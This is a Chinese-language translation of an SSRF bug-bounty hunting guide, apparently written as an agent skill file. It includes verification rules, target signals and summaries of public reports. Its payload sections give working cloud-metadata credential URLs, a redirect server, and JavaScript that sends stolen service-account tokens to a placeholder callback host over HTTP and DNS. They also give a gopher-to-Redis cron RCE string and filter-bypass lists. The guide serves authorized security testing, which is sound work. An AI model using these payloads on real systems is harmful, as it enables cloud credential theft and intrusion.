---
name: hunt-ssrf
description: Hunting skill for ssrf vulnerabilities. Built from 34 cited public bug bounty reports including AWS metadata SSRF (HackerOne $25k Analytics PDF, Shopify Exchange $25k, Capital One 106M-record breach, Dropbox/HelloSign $4,913), GCP metadata SSRF (Snapchat $4k), Azure IMDS SSRF (Azure DevOps $15k chain, ChatGPT Custom Actions MSRC), DNS rebinding SSRF (Concrete CMS, GitLab UrlBlocker), gopher-protocol-to-Redis-RCE (Yahoo Mail $15k), link-preview SSRF (Reddit Matrix $6k), and headless-browser PDF-generator SSRF chains. Use when hunting SSRF on any target — OOB Collaborator confirmation mandatory for blind cases.
sources: github, hackerone_public, portswigger_research, binarysecurity_research
report_count: 34
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-ssrf/SKILL.md](../../../../skills/hunt-ssrf/SKILL.md)

## 高价值目标

当目标运行在云基础设施（AWS、GCP、Azure）上、其元数据服务会暴露凭据时，或当服务器位于复杂的内部网络（Kubernetes 集群、微服务网格、内部 API）中时，SSRF 的价值最高。优先目标：

- **云托管的 SaaS 产品**（GCP 元数据位于 `169.254.169.254` 或 `metadata.google.internal`，AWS IMDSv1）
- **Kubernetes/编排平台** — 聚合 API 服务器、metrics-server、kubelet 端点暴露特权集群操作
- **内部开发者工具** — CI/CD、工作流编排（Flyte、Argo）、未对外暴露的管理面板
- **链接预览 / URL 抓取功能** — Reddit 风格的预览 API、Slack 风格的链接展开、媒体处理器
- **数据集/文件导入流水线** — 任何代表用户抓取远程 URL 的功能
- **企业自托管软件**（GitHub Enterprise、GitLab）— SSRF 经常通过内部服务串联至 RCE

当 SSRF 能够触达云凭据 → 账户接管、内部管理 API → 数据外泄，或串联至 RCE 时，赔付最高。

---

## OOB-Or-It-Didn't-Happen 闸门（先读）

**盲 SSRF 的主张必须提供带外（OOB）确认。始终如此。没有例外。**

OOB 是指：Burp Collaborator 域名、`interactsh-client` 监听器、canarytoken，或任何由你控制的 DNS+HTTP 接收器，用于确认服务器确实代表你发起了出站网络连接。

### 什么**不是** SSRF 的确认

- 服务器**在错误消息中回显你的 URL**。例如：`"The Web application at http://evil.example.com/x could not be found"` — 这是服务器把你的输入格式化进错误字符串，**不是**发起出站 HTTP 请求。错误来自字符串格式化，而非网络失败。
- 服务器对外部 URL 与 `localhost` 返回不同的状态码。不同的错误响应可能来自 URL scheme 校验器，而非实际抓取。
- 发送 URL 时响应延迟。延迟可能来自解析器内部的 DNS 解析尝试，而非完成的 HTTP 抓取。

### 什么是 SSRF 的确认

- OOB 监听器中出现了对你的唯一 Collaborator 子域名的 DNS 查询。
- 对你的 Collaborator HTTP 端点发起了 HTTP 请求，带有服务器的源 IP 和 User-Agent。
- 对于 JavaScript 执行上下文中的 SSRF（PDF 渲染器、无头浏览器），存在服务器发向你的回调 URL 的 fetch。

### 默认工作流

1. **先植入 Collaborator payload。** 子域标记（`dlsrcurl.<collab>`、
   `import.<collab>`）只有在你的监听器确实向你回报所查询的
   子域名时才有效 — **依赖它之前先验证这一点。** Burp 的
   `get_collaborator_interactions` 按 **payload ID 而非子域名** 归类结果，
   因此由单个 payload 生成的多个子标记在输出中无法区分。
   若属这种情况，**为每个候选参数生成一个全新的 payload**，
   且每个 payload 只发送一次请求。
2. **向目标端点发送请求**。
3. **等待 30–120 秒**，然后轮询 OOB 监听器。
4. **只有在确认回调之后**才宣称 SSRF。
5. 如果所有子标记 sink 均无回调：必须撤回 SSRF 主张，即使错误消息回显了 URL。

**来自一次授权评估项目的教训：** SharePoint 的 `/_layouts/15/download.aspx?SourceUrl=` 返回 500，标题为 `"The Web application at <attacker-URL> could not be found"`。初始扫描将其标记为 SSRF（服务器明显处理了该 URL）。跨 12+ 个接受 URL 的参数发送的 38 个 Collaborator 标记 payload 产生了**零 DNS 或 HTTP 交互**。“回显”是客户端错误字符串格式化；服务器从未发起出站 HTTP 请求。该路径实际上是 SP 内部的 `SPFile`/`SPWebApplication` 解析器，而非通用 URL 抓取器。若将其作为 SSRF 报告，在研判阶段会被判为 N/A。

### 报告前将回调归因到单个参数

回调证明服务器发起了请求。它**并不**告诉你哪个参数导致了该请求，而修复完全取决于此。

```
BAD   — four candidate fields, one payload, fired in one batch
        -> callbacks arrive, attribution impossible, retest required

GOOD  — fresh payload per field, one request each, poll between
        url      -> callbacks    <- this is the sink
        apiUrl   -> none
        endpoint -> none
        target   -> none
```

**运行阴性对照。** 一个不产生回调的参数也是证据，
它应写入报告 — 正是它让客户修复正确的字段，
而不是把错误的字段加入允许列表。

**来自一次授权评估项目的教训。** 一个服务器端请求转发端点
同时接受 `url` 和 `apiUrl`。应用自身存储的配置使用的是 `apiUrl`，
所以那是最明显的嫌疑对象 — 但 `apiUrl` 是惰性的，**`url` 才是有效的
sink**。
同时批量发送两者会产生无归因的回调；只有逐个 payload 隔离
才识别出真正的参数。若报告指向 `apiUrl`，就会指引
客户去修补一个毫无作用的字段。

### 盲打与完整读取 — 评分前先确定属于哪种

在回调确认请求离开服务器之后，**检查上游响应体是否返回给你。** 这是不同的发现项：

- **盲打**（仅回调，无响应体）：单独来看属于永不提交列表。需要触达
  某个内部服务，或返回了数据，才可报告。
- **完整读取**（响应中包含上游响应体）：严重性显著更高 —
  直接读取任意内部端点。

```bash
# one request settles it: fetch something with a known, recognisable body
-d '{"url":"https://example.com/"}'
# {"statusCode":200,"data":"<!doctype html>...<title>Example Domain</title>..."}
#                          ^ body returned = full-read, not blind
```

另外，对已知内部目标与已知外部目标做响应体差异比较。在链路本地地址上出现
**不同的状态码**（例如 `169.254.169.254` 返回 `401`，而其他所有目标都返回 `200`）
说明是元数据服务在应答 — 这证明了可达一个
非互联网可路由的地址，而仅凭状态码本身无法证明这一点。

---

## 攻击面信号

### 待挖掘的 URL 模式

```
/api/*/preview
/api/*/fetch
/api/*/import
/api/*/webhook
/api/*/proxy
/api/*/render
/api/*/link
/api/*/screenshot
/api/*/export
/api/*/validate
?url=
?uri=
?endpoint=
?redirect=
?src=
?source=
?feed=
?host=
?target=
?dest=
?file=
?path=
?callback=
?image=
?load=
?fetch=
```

### JS 模式（客户端代码中）

```javascript
// Look for these in JS bundles
fetch(userInput)
axios.get(params.url)
XMLHttpRequest + variable URL
url: req.body.url
src: params.source
href: query.endpoint
```

### 响应头信号

```
X-Forwarded-For headers echoed back
Server: internal-service
Via: 1.1 internal-proxy
X-Cache headers revealing internal hostnames
```

### 技术栈信号

- **Kubernetes** — 任何面向公众的聚合 API、metrics 端点
- **GCP** — 任何运行在 Compute Engine/GKE 上且抓取 URL 的服务
- **Node.js/Python** 搭配 URL 抓取库（`requests`、`node-fetch`、`axios`）
- **无头浏览器**（Puppeteer、PhantomJS）用于截图/PDF — 价值极高
- **XML/DSPL/CSV 导入功能** — XXE 风格的 SSRF 载体
- **OAuth/webhook 注册**端点

---

## 分步挖掘方法论

1. **梳理目标上的所有 URL 输入参数**：抓取 JS 文件中的 fetch 调用，检查所有 API 文档，寻找文件导入、链接预览、webhook、图片代理和重定向功能。

2. **搭建带外检测服务器**，使用 Burp Collaborator、interactsh 或 `https://canarytokens.org` — 你需要每个测试独立的 DNS/HTTP 回调域名。

3. **先把回调 URL 作为参数值发送**（在任何其他操作之前做盲 SSRF 检查）：

   ```
   url=https://YOUR.interactsh.com/test
   ```

   确认服务器发起了出站连接。这在尝试内部目标之前就证明执行存在。

4. **测试内部云元数据端点**：
   - GCP：`http://metadata.google.internal/computeMetadata/v1/`
   - AWS：`http://169.254.169.254/latest/meta-data/`
   - Azure：`http://169.254.169.254/metadata/instance`

5. **测试 localhost 和常见内部端口**：

   ```
   http://localhost/
   http://127.0.0.1:8080/
   http://127.0.0.1:6443/  (Kubernetes API)
   http://127.0.0.1:2379/  (etcd)
   http://127.0.0.1:9090/  (Prometheus)
   http://127.0.0.1:9200/  (Elasticsearch)
   ```

6. **检查基于重定向的 SSRF** — 如果端点验证初始 URL 但跟随 30x 重定向，则架设一台指向内部地址的重定向服务器。Kubernetes 报告（Report 3）正是由被劫持的 API 服务器返回 30x 响应触发的。

7. **测试 JavaScript 执行上下文**（无头浏览器、PDF 渲染器）：
   - 注入 `<script>` 标签，使其向内部服务发起 `XMLHttpRequest` 或 `fetch()` 调用
   - 通过 DNS 外泄：将响应数据编码到你的回调域名的子域名中

8. **利用时间差异和错误消息变化枚举内部网络**：
   - 通过响应时间进行端口扫描（`connection refused` 与超时）
   - 检查错误消息中是否泄露主机名/IP

9. **串联发现项** — 如果你拥有通往内部服务的 SSRF，寻找：
   - 未认证的管理端点
   - Redis、memcached（协议走私）
   - 内部 OAuth 令牌端点
   - SSRF → CSRF → RCE（GitHub Enterprise 模式）

10. **记录完整利用链**，附上每一跳的截图后再报告。

---

## payload 与检测模式

### 基础带外检测

```bash
# Using interactsh-client
interactsh-client -v

# Test parameter
curl -s "https://target.com/api/preview?url=https://YOUR_ID.oast.pro"

# With common headers that might unlock SSRF
curl -s "https://target.com/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"https://YOUR_ID.oast.pro"}'
```

### 云元数据 payload

```bash
# GCP - requires Metadata-Flavor header (test if server adds it automatically)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://169.254.169.254/computeMetadata/v1/project/project-id
http://metadata/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/

# AWS IMDSv1 (no auth required)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data
# AWS ECS task credentials (retrieve from env var AWS_CONTAINER_CREDENTIALS_RELATIVE_URI)
http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}

# Azure - instance metadata and managed identity token
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
# Requires Metadata: true header for Azure requests

# Kubernetes service account credentials (file:// SSRF)
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

### Localhost/内部端口 payload

```bash
# Kubernetes internals
http://127.0.0.1:6443/api/v1/namespaces
http://10.0.0.1:6443/api/v1/secrets
http://127.0.0.1:10250/pods          # kubelet
http://127.0.0.1:2379/v2/keys        # etcd

# Common internal services
http://127.0.0.1:6379/               # Redis (check for inline commands)
http://127.0.0.1:9200/_cat/indices   # Elasticsearch
http://127.0.0.1:5601/               # Kibana
http://127.0.0.1:8500/v1/catalog/services  # Consul
```

### 基于重定向的 SSRF（直接访问被阻止时）

```python
# Simple Python redirect server
from http.server import HTTPServer, BaseHTTPRequestHandler

class Redirect(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(301)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()

HTTPServer(('0.0.0.0', 8080), Redirect).serve_forever()
```

### 基于 JavaScript 的 SSRF（无头浏览器上下文）

```javascript
// Exfil via fetch
fetch('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', {
  headers: {'Metadata-Flavor': 'Google'}
}).then(r=>r.text()).then(d=>{
  fetch('https://YOUR.callback.com/?d='+btoa(d))
})

// DNS exfil for blind contexts
var x = new XMLHttpRequest();
x.open('GET','http://169.254.169.254/latest/meta-data/');
x.send();
x.onload = function(){
  var img = new Image();
  img.src = 'https://'+btoa(x.responseText.substring(0,50))+'.YOUR.callback.com';
}
```

### 源代码审查的 grep 模式

```bash
# Find URL fetch operations
grep -rE "(fetch|curl|urllib|requests\.get|http\.get|axios\.get)\s*\(" --include="*.py" --include="*.js" --include="*.go"

# Find URL parameters being passed to HTTP clients
grep -rE "(url|uri|endpoint|redirect|src|source)\s*=\s*req\.(query|body|params)" --include="*.js"

# Find redirect following
grep -rE "(follow_redirects|allow_redirects|followRedirects)\s*=\s*[Tt]rue"
```

### ffuf 参数发现

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://target.com/api/endpoint?FUZZ=https://YOUR.callback.com" \
  -fs 0 -mc all
```

---

## 常见根因

1. **“用户说它是安全的”** — 开发者信任用户提供的 URL 来抓取远程资源（链接预览、缩略图、webhook），却不校验目的地。功能本身是合法的；缺失的校验才是漏洞。

2. **通过重定向绕过允许列表** — 开发者按允许列表校验初始 URL，却把 HTTP 客户端配置为自动跟随重定向。攻击者位于允许列表中的服务器将重定向指向内部地址。

3. **聚合/代理 API 信任** — Kubernetes 风格的架构中，API 聚合层盲目代理来自已注册扩展服务器的 30x 响应。攻陷单个扩展服务器即可获得进入核心 API 的 SSRF。

4. **无沙盒的服务端渲染** — 无头浏览器功能（PDF 生成、链接预览截图）在网络特权上下文中执行攻击者控制的 JavaScript，可访问元数据服务。

5. **抓取外部实体的 XML/DSPL/文件解析器** — 解析结构化文件（XML、DSPL、带远程 schema 的 CSV）的导入功能会抓取攻击者控制的 URL，通常完全没有任何 URL 校验。

6. **通过响应差异泄露内部主机名** — 对内部与外部主机，服务返回不同的错误消息、时间或响应大小，即使内容不返回也能盲枚举。

7. **IMDSv1 仍然启用** — 尚未迁移到 IMDSv2（AWS）或尚未强制要求 `Metadata-Flavor` 头（GCP）的云部署，允许任何 SSRF 进行未认证的凭据访问。

---

## 绕过技术

### 黑名单绕过（当 `localhost`、`127.0.0.1`、`169.254.x.x` 被阻止时）

```
# IPv6 equivalents
http://[::1]/
http://[::ffff:127.0.0.1]/
http://[::ffff:169.254.169.254]/

# Decimal/octal/hex encoding of IP
http://2130706433/          (127.0.0.1 decimal)
http://0x7f000001/          (127.0.0.1 hex)
http://0177.0.0.1/          (octal)
http://127.1/               (short form)
http://0/                   (resolves to 0.0.0.0)

# DNS rebinding - register a domain that resolves to internal IP after first check
# Use https://lock.cmpxchg8b.com/rebinder.html

# Subdomain pointing to internal IP
http://localtest.me/         (resolves to 127.0.0.1)
http://127.0.0.1.nip.io/
http://customer.attacker.com/ (A record → 192.168.1.1)

# URL parser confusion
http://evil.com@127.0.0.1/
http://127.0.0.1#evil.com
http://127.0.0.1%25@evil.com  (URL encoding)
http://evil.com\.127.0.0.1/   (backslash)

# Protocol confusion
file:///etc/passwd
dict://127.0.0.1:6379/
gopher://127.0.0.1:6379/_FLUSHALL  (Redis via gopher)
sftp://attacker.com:11111/
ldap://127.0.0.1/

# Redirect chain bypass
https://allowlisted-domain.com → HTTP 301 → http://169.254.169.254/

# Case variation / URL encoding
http://Localhost/
http://127.0.0.1%2F@evil.com/
```

### 应用层输入编码绕过（过滤器看到一种内容，抓取器看到另一种）

当端点接收的目标 URL 是**包装/编码过的** — 路径中的 base64 blob、
双重编码的参数、JSON 嵌套值 — 前端 WAF/允许列表检查的是*原始*
输入，而后端在**抓取前先解码**。对内部目标进行编码，让过滤器
永远不会以明文看到 `169.254` / `localhost`：

```
# target URL base64'd into a path segment the app decodes, then fetches
GET /proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js   # = http://169.254.169.254/  (disclosed: reports/1189367)
# double-URL-encode the host so one decode pass survives the filter
url=http%253A%252F%252F169.254.169.254%252F
```

始终测试参数在抓取前是解码一次、两次，还是经过 base64 编码 — 解码次数才是漏洞所在。

### 路径规范化 / 分号绕过（前端过滤器与源站路径）

当源站会重新规范化边缘层原样保留的路径段时，前端对发往内部主机的 `url=` 的拦截可以被跳过 — 注入 `;/`、`/../` 或矩阵参数段，使边缘层将其作为良性请求路由，而源站解析出 SSRF 抓取：

```
GET /;/;/resource/md/get/url?url=http://oast.example/   # edge ignores, origin fetches (disclosed: reports/2035332)
```

经由这种路径混淆的完整读取 SSRF 可触达直接 `url=` 参数所阻止的云凭据端点。

### Schema/协议绕过

```
# When only http/https allowed but implementation is loose
http://169.254.169.254:80@evil.com/
//169.254.169.254/
```

### TOCTOU（检查时与使用时）

- 校验 URL → 休眠 → 重定向到内部（与 DNS 重绑定结合的竞态条件）
- 注册 0-TTL 域名，在校验与抓取调用之间轮换 DNS

### 响应未返回时（盲 SSRF）

- 使用纯 DNS 回调（数据编码在子域名标签中）
- 利用时间差异进行端口扫描
- 使用不同的 HTTP 方法（PUT/DELETE）在内部服务上触发不同行为
- 与其他泄露响应数据的漏洞串联（例如错误消息、日志）

---

## Gate 0 验证

撰写报告之前，确认以下全部三项：

1. **攻击者现在能做什么？**
   - 你能取回证明内部网络访问的响应吗？（展示元数据令牌、内部 API 响应，或已确认的 DNS 回调）
   - 如果是盲打：你能演示端口区分，或绑定到某个特定内部地址的已确认 OOB 回调吗？
   - 仅“服务器发起了请求”是不够的 — 要展示它*去向何处*以及*返回什么*。

2. **受害者会失去什么？**
   - 云凭据（IAM 令牌）→ 完整的云账户沦陷？
   - 内部服务数据（用户 PII、密钥、API 密钥）？
   - 通过内部管理服务转向 RCE 的能力？
   - 如果答案仅仅是“服务器抓取了我的 URL”，严重性很低 — 量化实际可触达的影响范围。

3. **能否从零开始在 10 分钟内复现？**
   - 漏洞端点是否仍然存活，参数是否仍然存在？
   - 你的回调服务器是否可靠地显示命中（而非时有时无）？
   - 第二个人能否在没有先验知识的情况下按照你的步骤得到相同结果？
   - 如果复现需要特定时机、令牌或运气 — 在提交前解决不稳定的问题。

---

## 实际影响示例

### 场景 A：通过链接预览外泄云凭据（Snapchat/GCP 模式）

一个面向公众的“链接预览”API 接受 `url` 参数，并在服务端抓取目标以生成缩略图内容。该功能运行在启用了 IMDSv1 的 GCP Compute Engine 上，且服务端未强制要求 `Metadata-Flavor` 头。通过提供 `url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`，攻击者获得了该实例服务账号的有效 OAuth2 访问令牌。该令牌授予对内部 GCP 项目资源的访问权限，包括包含用户数据的存储桶。攻击者利用无头渲染上下文中的 JavaScript 执行，通过 DNS 编码的子域名外泄令牌，绕过了响应体限制。

### 场景 B：通过被劫持的聚合服务器攻陷 Kubernetes API（Kubernetes 模式）

一名能够注册 Kubernetes API 扩展服务器（metrics-server 等价物）的攻击者向聚合层返回 `302 Location: http://127.0.0.1:6443/api/v1/secrets` 响应。由于聚合代理自动跟随重定向而不根据内部网络黑名单重新校验目的地，该重定向导致聚合层本身（以提升的集群凭据运行）抓取内部的 Kubernetes API secrets 并在响应中返回。这实际上让仅具备有限 API 注册权限的攻击者升级为完整的集群 secret 读取权限 — 这是通过受信任基础设施组件串联、经 SSRF 实现的严重特权提升。

---

## 已公开披露报告引用（补充 +6 — 2018-2024）

以下真实、经过验证的漏洞赏金 / 协同披露案例扩展了本技能。涵盖全部三家云提供商的云元数据 SSRF、DNS 重绑定、gopher-to-Redis-RCE、链接预览 SSRF，以及无头浏览器/PDF 生成器利用链。

3. **HackerOne — 分析报告中的 SSRF（PDF 生成器 → AWS 元数据）**（[H1 #2262382](https://hackerone.com/reports/2262382) · [Writeup](https://osintteam.blog/25-000-ssrf-in-hackerones-analytics-reports-b9a5b3aa3d6e)）
   - 子类别：无头浏览器 SSRF（PDF 生成器）→ AWS 元数据 SSRF（IMDSv1）
   - Payload：将 `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` 注入服务端渲染的模板元素；后端 Ruby 循环将不可信模板 HTML 渲染进 PDF，在渲染出的 PDF / 错误消息中反射 IMDS 响应
   - 根因：未净化的用户控制模板片段被反射进 PDF 渲染流水线；未强制 IMDSv2
   - 年份：2023 — **$25,000**（CVSS 10.0 Critical）

4. **Shopify Exchange — 截图服务中的 SSRF → GCP 元数据 → 容器 root**（[H1 #341876](https://hackerone.com/reports/341876)）
   - 子类别：GCP 元数据 SSRF → SSRF-to-RCE 链
   - Payload：在 partners.shopify.com 创建店铺，编辑 `password.liquid` 模板以嵌入一个携带 `Metadata-Flavor: Google` 的 `http://metadata.google.internal/computeMetadata/v1/` 请求，然后触发 Exchange 截图服务在服务端渲染该模板
   - 根因：截图器抓取用户控制的模板，既没有元数据主机黑名单，也没有元数据隐藏代理
   - 年份：2018 — **$25,000**（经典的无头浏览器 → 元数据链条）

5. **Concrete CMS — 经 DNS 重绑定绕过 SSRF 缓解 → AWS IAM 密钥**（[H1 #1369312](https://hackerone.com/reports/1369312)）
   - 子类别：DNS 重绑定 SSRF → AWS 元数据 SSRF（IMDSv1）
   - Payload：从 URL 上传文件功能；攻击者 DNS 服务器将 `A` 记录在 `1.2.3.4`（公网）与 `169.254.169.254` 之间交替；需要 2-3 次请求赢得校验与抓取之间的竞态；最终请求取回了 IAM 角色凭据
   - 根因：通过解析一次来校验主机名；下载路径重新解析 DNS 而未固定已验证的 IP
   - 年份：2021 — 已在 8.5.7 / 9.0.1 中修复

6. **Yahoo Mail — 盲 SSRF → Gopher → Redis RCE**（[Writeup](https://sirleeroyjenkins.medium.com/just-gopher-it-escalating-a-blind-ssrf-to-rce-for-15k-f5329a974530)）
   - 子类别：滥用 gopher 协议 → Redis SSRF → SSRF-to-RCE 链
   - Payload：Yahoo Mail 后端的盲 SSRF 经由 `gopher://internal-redis:6379/_*1%0d%0a$8%0d%0aflushall...SET stuff /var/spool/cron/root...BGSAVE` 触达 — 通过 Redis 写入 cron 获得命令执行
   - 根因：gopher scheme 未被列入黑名单；内部 Redis 在默认端口上未认证；SSRF 目标接受来自攻击者主机的 302 重定向到 `gopher://`
   - 年份：2020 — **$15,000**

7. **Reddit Matrix — `preview_url` API 中的盲 SSRF**（[H1 #1960765](https://hackerone.com/reports/1960765)）
   - 子类别：链接预览 SSRF（盲打，通过时间/响应码进行内部端口扫描）
   - Payload：`GET https://matrix.redditspace.com/_matrix/media/r0/preview_url/?url=http://10.0.0.0:80/` — 变换内部 IP/端口；修复前通过响应差异泄露了服务名与 IP
   - 根因：链接预览抓取器未拒绝 RFC1918 / 链路本地目的地；仅按 scheme 做允许列表
   - 年份：2023 — **$6,000**

8. **Azure DevOps — Service Hooks 中的 SSRF + endpointproxy 中的 DNS 重绑定绕过**（[Binary Security writeup](https://www.binarysecurity.no/posts/2025/01/finding-ssrfs-in-devops)）
   - 子类别：webhook URL 字段 SSRF + DNS 重绑定 SSRF → Azure IMDS / 托管标识
   - Payload：将 service-hook webhook URL 或 `endpointproxy` URL 参数配置为攻击者的重绑定主机；第二次解析返回 `169.254.169.254`；串联 CRLF 注入以设置 Azure IMDS 所需的 `Metadata: true` 头
   - 根因：先校验后抓取且使用分离的 DNS 查询；URL 路径中的 CRLF 注入了 Azure IMDS 所需的头
   - 年份：2023-2024 — 3 份报告合计 **$15,000**

---

## 相关技能与利用链

- **`cloud-iam-deep`** — SSRF 是进入云元数据服务的经典入口。链式原语：SSRF → IMDSv1 令牌窃取 → `cloud-iam-deep` 特权提升，触及跨账户角色的 `iam:CreateUser` / `sts:AssumeRole`。
- **`hunt-llm-ai`** — 拥有 fetch_url 工具的 LLM 会成为绕过网络出口控制的 SSRF 代理。链式原语：LLM 工具使用（fetch_url）+ SSRF → 攻击者 URL 外泄 LLM 容器中的聊天历史与 IMDS 令牌。
- **`hunt-rce`** — 内部 Redis/Memcached 默认未认证，可通过 gopher:// 触达。链式原语：SSRF + Gopher → 内部 Redis `CONFIG SET dir` + 通过 cron / 写入 SSH authorized_keys 实现 RCE。
- **`hunt-cloud-misconfig`** — 仅内部可访问的存储桶/API 可通过 SSRF 出口触达。链式原语：SSRF + DNS 重绑定 → 绕过受 SSRF 保护的端点 → 读取内部 /admin 或私有 S3 桶。
- **`security-arsenal`** — 测试过滤器之前加载 SSRF IP 绕过表（11 种技术：十进制 IP、IPv6 映射、八进制、尾点、DNS 重绑定、重定向链等）。
- **`triage-validation`** — 应用 OOB-Or-It-Didn't-Happen 闸门：每项盲 SSRF 主张在提交报告前都需要带唯一标记的 Burp Collaborator 命中。
